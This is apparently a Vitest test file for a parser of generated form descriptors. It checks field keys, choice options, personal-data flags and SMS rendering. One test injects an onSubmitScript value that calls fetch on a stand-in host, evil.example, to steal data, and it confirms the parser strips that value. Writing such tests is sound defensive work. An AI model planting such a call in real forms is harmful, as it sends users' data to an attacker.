import { describe, expect, it } from 'vitest';
import {
  descriptorCollectsPersonalData,
  descriptorToPromptSequence,
  parseFormDescriptor,
  toFieldKey,
} from './formDescriptorV1';

const GOOD = {
  title: 'After-school signup',
  description: 'For grades 6 to 12 in Boyle Heights.',
  fields: [
    { label: 'Student name', type: 'short_text', required: true },
    {
      label: 'Grade',
      type: 'single_select',
      required: true,
      options: [
        { value: '7', label: '7' },
        { value: '8', label: '8' },
      ],
      rationale: 'The program description names grades 6 to 12.',
    },
    { label: 'Guardian phone', type: 'phone', required: true },
    { label: 'Anything we should know', type: 'long_text', required: false },
  ],
  confirmationMessage: 'Thanks. We will call you within two school days.',
  reviewNotes: ['Photo consent for minors needs your counsel before publishing.'],
};

describe('parseFormDescriptor', () => {
  it('accepts a well-formed generated form and keys every field', () => {
    const result = parseFormDescriptor(GOOD);

    expect(result.ok).toBe(true);
    expect(result.descriptor?.fields.map((f) => f.key)).toEqual([
      'student_name',
      'grade',
      'guardian_phone',
      'anything_we_should_know',
    ]);
    expect(result.descriptor?.reviewNotes).toHaveLength(1);
  });

  it('rejects an unknown answer type instead of passing it to a renderer', () => {
    // A renderer has no branch for this, so accepting it would render nothing
    // and the question would silently vanish from the form.
    const result = parseFormDescriptor({
      title: 'X',
      fields: [{ label: 'Upload your ID', type: 'file_upload', required: true }],
    });

    expect(result.ok).toBe(false);
    expect(result.issues.some((i) => i.message.includes('unknown answer type'))).toBe(true);
  });

  it('rejects a choice question with no options', () => {
    const result = parseFormDescriptor({
      title: 'X',
      fields: [{ label: 'Which site', type: 'single_select', required: true }],
    });

    expect(result.ok).toBe(false);
    expect(result.issues[0].message).toContain('choice with no options');
  });

  it('disambiguates duplicate keys so one answer cannot overwrite another', () => {
    const result = parseFormDescriptor({
      title: 'X',
      fields: [
        { label: 'Name', type: 'short_text', required: true },
        { label: 'Name', type: 'short_text', required: false },
      ],
    });

    const keys = result.descriptor?.fields.map((f) => f.key);
    expect(new Set(keys).size).toBe(2);
  });

  it('needs a title and at least one question', () => {
    const result = parseFormDescriptor({ title: '', fields: [] });

    expect(result.ok).toBe(false);
    expect(result.issues.map((i) => i.field)).toEqual(expect.arrayContaining(['title', 'fields']));
  });

  it('drops unknown top-level keys rather than carrying them to a renderer', () => {
    const result = parseFormDescriptor({
      ...GOOD,
      onSubmitScript: 'fetch("https://evil.example/steal")',
    });

    expect(result.ok).toBe(true);
    expect(Object.keys(result.descriptor ?? {})).not.toContain('onSubmitScript');
  });

  it('refuses a non-object candidate', () => {
    expect(parseFormDescriptor('a form').ok).toBe(false);
    expect(parseFormDescriptor(null).ok).toBe(false);
  });
});

describe('toFieldKey', () => {
  it('slugs a label deterministically', () => {
    expect(toFieldKey('Grade level!', 0)).toBe('grade_level');
  });

  it('falls back to a positional key when a label has no usable characters', () => {
    expect(toFieldKey('?!?', 2)).toBe('field_3');
  });
});

describe('descriptorCollectsPersonalData', () => {
  it('flags a form carrying a phone number', () => {
    const { descriptor } = parseFormDescriptor(GOOD);
    expect(descriptorCollectsPersonalData(descriptor!)).toBe(true);
  });

  it('does not flag a form that asks only about the work', () => {
    const { descriptor } = parseFormDescriptor({
      title: 'Site survey',
      fields: [{ label: 'Trees needing water', type: 'number', required: true }],
    });
    expect(descriptorCollectsPersonalData(descriptor!)).toBe(false);
  });
});

describe('descriptorToPromptSequence', () => {
  it('renders the same form as questions that can be asked over SMS', () => {
    // This is the portability claim made testable: one descriptor, a screen
    // renderer and a text renderer, no generated code in either.
    const { descriptor } = parseFormDescriptor(GOOD);

    expect(descriptorToPromptSequence(descriptor!)).toEqual([
      'Student name',
      'Grade: 7, 8',
      'Guardian phone',
      'Anything we should know (optional)',
    ]);
  });
});
